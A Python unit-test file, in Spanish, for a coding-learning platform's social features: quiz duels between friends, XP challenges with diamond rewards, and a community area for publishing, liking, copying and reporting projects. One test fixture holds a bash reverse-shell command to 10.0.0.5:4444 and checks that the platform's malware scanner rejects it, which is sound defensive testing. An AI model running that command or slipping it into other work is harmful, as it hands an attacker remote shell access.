"""Duelos 1 contra 1, retos entre amigos y Comunidad."""
import tempfile
import unittest
from datetime import date, timedelta

from models import DailyActivity, Duelo, Friendship, ProyectoPublicado, Profile, User, UserWorkspace, db, utcnow
from tests.test_enganche import Base


class SocialBase(Base):
    def setUp(self):
        super().setUp()
        self.app.config["ALMACEN_ARCHIVOS"] = tempfile.mkdtemp()
        # Más preguntas para que haya 5 en el duelo
        from models import Challenge
        for i in range(4):
            db.session.add(Challenge(nivel_id=self.nivel.id, orden=10 + i, tipo="completar", enunciado=f"Completa {i}", codigo="", opciones=[],
                                     respuesta="print", explicacion="", datos={}))
        p = self.perfil(); p.curso_actual_id = self.nivel.seccion.etapa.curso_id
        db.session.commit()
        self.luis = self.cliente("luis@example.com", "Luis")
        self.luis_id = User.query.filter_by(email="luis@example.com").one().id
        db.session.add(Friendship(de_usuario_id=self.uid, a_usuario_id=self.luis_id, estado="aceptada"))
        db.session.commit()

    def jugar(self, c, did, bien):
        d = self.post(c, f"/api/duelos/{did}/empezar").get_json()
        from models import Challenge
        ultimo = None
        for k, q in enumerate(d["preguntas"]):
            r = db.session.get(Challenge, q["id"])
            resp = r.respuesta if k < bien else "mal"
            ultimo = self.post(c, f"/api/duelos/{did}/responder", {"respuesta": resp}).get_json()
        return ultimo


class DueloTest(SocialBase):
    def test_duelo_completo_gana_quien_acierta_mas(self):
        r = self.post(self.ana, "/api/duelos/", {"amigo_id": self.luis_id})
        self.assertEqual(r.status_code, 201, r.get_json())
        did = r.get_json()["duelo"]["id"]
        fin_ana = self.jugar(self.ana, did, 4)
        self.assertEqual(fin_ana["duelo"]["mi_estado"], "terminado")
        self.assertIsNone(fin_ana["duelo"]["sus_aciertos"])            # aún no se ve el puntaje del rival
        diamantes = self.perfil(self.luis_id).diamante
        fin_luis = self.jugar(self.luis, did, 5)
        self.assertEqual(fin_luis["duelo"]["resultado"], "gane")
        self.assertEqual(fin_luis["duelo"]["sus_aciertos"], 4)
        from models import LogroObtenido
        from servicios.enganche import POR_CLAVE_LOGRO
        de_logros = sum(POR_CLAVE_LOGRO[l.clave][5] for l in LogroObtenido.query.filter_by(usuario_id=self.luis_id).all())
        # (los encargos del día cambian con la fecha y también dan diamantes; los logros ya se contaron arriba)
        de_encargos = sum((d.get("datos") or {}).get("diamante", 0) for d in fin_luis.get("desafios_completados") or []
                          if not str(d.get("clave", "")).startswith(("logro_", "duelo_")))
        self.assertEqual(self.perfil(self.luis_id).diamante, diamantes + 30 + de_logros + de_encargos)
        self.assertTrue(any(p["clave"] == f"duelo_{did}" for p in fin_luis["desafios_completados"]))
        lista = self.get(self.ana, "/api/duelos/").get_json()
        self.assertEqual(lista["duelos"][0]["resultado"], "perdi")
        # No se puede volver a responder
        self.assertEqual(self.post(self.ana, f"/api/duelos/{did}/responder", {"respuesta": "a"}).status_code, 400)

    def test_solo_amigos_y_preguntas_sin_respuesta(self):
        extra = self.cliente("x@example.com", "Xavi")
        x_id = User.query.filter_by(email="x@example.com").one().id
        self.assertEqual(self.post(self.ana, "/api/duelos/", {"amigo_id": x_id}).status_code, 400)
        did = self.post(self.ana, "/api/duelos/", {"amigo_id": self.luis_id}).get_json()["duelo"]["id"]
        self.assertEqual(self.get(extra, f"/api/duelos/{did}").status_code, 404)
        preguntas = self.post(self.ana, f"/api/duelos/{did}/empezar").get_json()["preguntas"]
        self.assertTrue(all("respuesta" not in q for q in preguntas))

    def test_vence_y_gana_el_que_jugo(self):
        did = self.post(self.ana, "/api/duelos/", {"amigo_id": self.luis_id}).get_json()["duelo"]["id"]
        self.jugar(self.ana, did, 2)
        d = db.session.get(Duelo, did); d.vence_en = utcnow() - timedelta(minutes=1); db.session.commit()
        item = self.get(self.ana, f"/api/duelos/{did}").get_json()["duelo"]
        self.assertEqual(item["resultado"], "gane")

    def test_duelo_de_tres_con_dificultad_progresiva(self):
        luz = self.cliente("luz@example.com", "Luz")
        luz_id = User.query.filter_by(email="luz@example.com").one().id
        db.session.add(Friendship(de_usuario_id=self.uid, a_usuario_id=luz_id, estado="aceptada")); db.session.commit()
        r = self.post(self.ana, "/api/duelos/", {"amigos": [self.luis_id, luz_id], "dificultad": "progresiva", "preguntas": 5})
        self.assertEqual(r.status_code, 201, r.get_json())
        d = r.get_json()["duelo"]
        self.assertEqual(d["cuantos"], 3)
        self.assertEqual(d["dificultad_txt"], "De fácil a difícil")
        did = d["id"]
        self.jugar(self.ana, did, 3)
        self.jugar(luz, did, 5)
        fin = self.jugar(self.luis, did, 1)["duelo"]
        self.assertEqual(fin["estado"], "terminado")
        self.assertEqual([(x["nombre"], x["puesto"]) for x in fin["jugadores"]], [("Luz", 1), ("Ana", 2), ("Luis", 3)])
        self.assertEqual(fin["mi_puesto"], 3)
        self.assertEqual(self.get(luz, f"/api/duelos/{did}").get_json()["duelo"]["resultado"], "gane")
        # Dificultad inventada: error
        self.assertEqual(self.post(self.ana, "/api/duelos/", {"amigos": [self.luis_id], "dificultad": "imposible"}).status_code, 400)

    def test_rechazar(self):
        did = self.post(self.ana, "/api/duelos/", {"amigo_id": self.luis_id}).get_json()["duelo"]["id"]
        self.assertEqual(self.post(self.ana, f"/api/duelos/{did}/rechazar").status_code, 400)   # solo el retado
        self.assertEqual(self.post(self.luis, f"/api/duelos/{did}/rechazar").status_code, 200)
        self.assertEqual(db.session.get(Duelo, did).estado, "rechazado")     # quien organiza se quedó solo


class RetoAmigoTest(SocialBase):
    def test_reto_de_xp_con_premio(self):
        r = self.post(self.ana, "/api/retos-amigos/", {"amigo_id": self.luis_id, "tipo": "xp", "meta": 60, "dias": 3})
        self.assertEqual(r.status_code, 201, r.get_json())
        rid = r.get_json()["reto"]["id"]
        self.assertEqual(self.post(self.ana, f"/api/retos-amigos/{rid}/aceptar").status_code, 400)
        self.assertEqual(self.post(self.luis, f"/api/retos-amigos/{rid}/aceptar").status_code, 200)
        db.session.add(DailyActivity(usuario_id=self.luis_id, fecha=date.today(), xp=80, niveles=2, perfectos=0, lecciones=0, mensajes=0, ia=0, ejecuciones=0))
        db.session.commit()
        antes = self.perfil(self.luis_id).diamante
        d = self.get(self.luis, "/api/retos-amigos/").get_json()
        self.assertTrue(d["retos"][0]["lo_logre"])
        self.assertEqual(len(d["premios"]), 1)
        self.assertEqual(self.perfil(self.luis_id).diamante, antes + 50)
        self.assertEqual(self.get(self.luis, "/api/retos-amigos/").get_json()["premios"], [])   # una sola vez
        self.assertEqual(self.get(self.ana, "/api/retos-amigos/").get_json()["retos"][0]["suyo"], 80)

    def test_dias_no_puede_superar_el_plazo(self):
        self.assertEqual(self.post(self.ana, "/api/retos-amigos/", {"amigo_id": self.luis_id, "tipo": "dias", "meta": 9, "dias": 5}).status_code, 400)


class ComunidadTest(SocialBase):
    def proyecto(self, files):
        from rutas.trabajo import _escribir_proyecto, dueno_de
        u = db.session.get(User, self.uid)
        db.session.add(UserWorkspace(usuario_id=self.uid, archivos={}, carpetas=[], git={})); db.session.commit()
        with self.app.test_request_context():
            _escribir_proyecto(self.uid, {"files": files, "folders": [], "git": {}, "_dueno": dueno_de(u)})

    def test_publicar_ver_gustar_copiar_y_pagina_en_vivo(self):
        self.proyecto({"web/index.html": "<h1>Hola</h1>", "web/estilos.css": "h1{color:red}", "web/node_modules/x.js": "x", "otro.py": "print(1)"})
        r = self.post(self.ana, "/api/comunidad/", {"titulo": "Mi página", "descripcion": "Prueba", "carpeta": "web"})
        self.assertEqual(r.status_code, 201, r.get_json())
        pid = r.get_json()["proyecto"]["id"]
        p = db.session.get(ProyectoPublicado, pid)
        self.assertEqual(sorted(p.archivos), ["estilos.css", "index.html"])
        self.assertTrue(p.web)
        lista = self.get(self.luis, "/api/comunidad/?orden=nuevos").get_json()["proyectos"]
        self.assertEqual(lista[0]["titulo"], "Mi página")
        self.assertEqual(self.post(self.luis, f"/api/comunidad/{pid}/megusta").get_json()["me_gusta"], 1)
        self.assertEqual(self.post(self.luis, f"/api/comunidad/{pid}/copiar").get_json()["carpeta"], "comunidad/mi-p-gina")
        from rutas.trabajo import leer_proyecto
        with self.app.test_request_context():
            copia = leer_proyecto(UserWorkspace.query.filter_by(usuario_id=self.luis_id).one())
        self.assertEqual(copia["files"]["comunidad/mi-p-gina/index.html"], "<h1>Hola</h1>")
        # Página en vivo, aislada
        c = self.app.test_client()
        self.assertEqual(c.get(f"/c/{pid}/__cc_proyecto").get_json()["files"]["index.html"], "<h1>Hola</h1>")
        r = c.get(f"/c/{pid}/estilos.css")
        self.assertIn("sandbox", r.headers["Content-Security-Policy"])
        self.assertEqual(r.get_data(as_text=True), "h1{color:red}")

    def test_antivirus_y_reportes_ocultan(self):
        self.proyecto({"x.sh": "bash -i >& /dev/tcp/10.0.0.5/4444 0>&1\n"})
        r = self.post(self.ana, "/api/comunidad/", {"titulo": "Script", "carpeta": ""})
        self.assertEqual(r.status_code, 400)
        self.assertIn("escudo", r.get_json()["error"])
        p = ProyectoPublicado(usuario_id=self.uid, titulo="Algo", archivos={"a.py": "print(1)"}, lenguaje="Python")
        db.session.add(p); db.session.commit()
        for i in range(3):
            c = self.cliente(f"r{i}@example.com", f"R{i}")
            self.post(c, f"/api/comunidad/{p.id}/reportar", {"motivo": "spam"})
        db.session.expire_all()
        self.assertTrue(db.session.get(ProyectoPublicado, p.id).oculto)
        self.assertEqual(self.get(self.luis, f"/api/comunidad/{p.id}").status_code, 404)
        self.assertEqual(self.app.test_client().get(f"/c/{p.id}/a.py").status_code, 404)


if __name__ == "__main__":
    unittest.main()
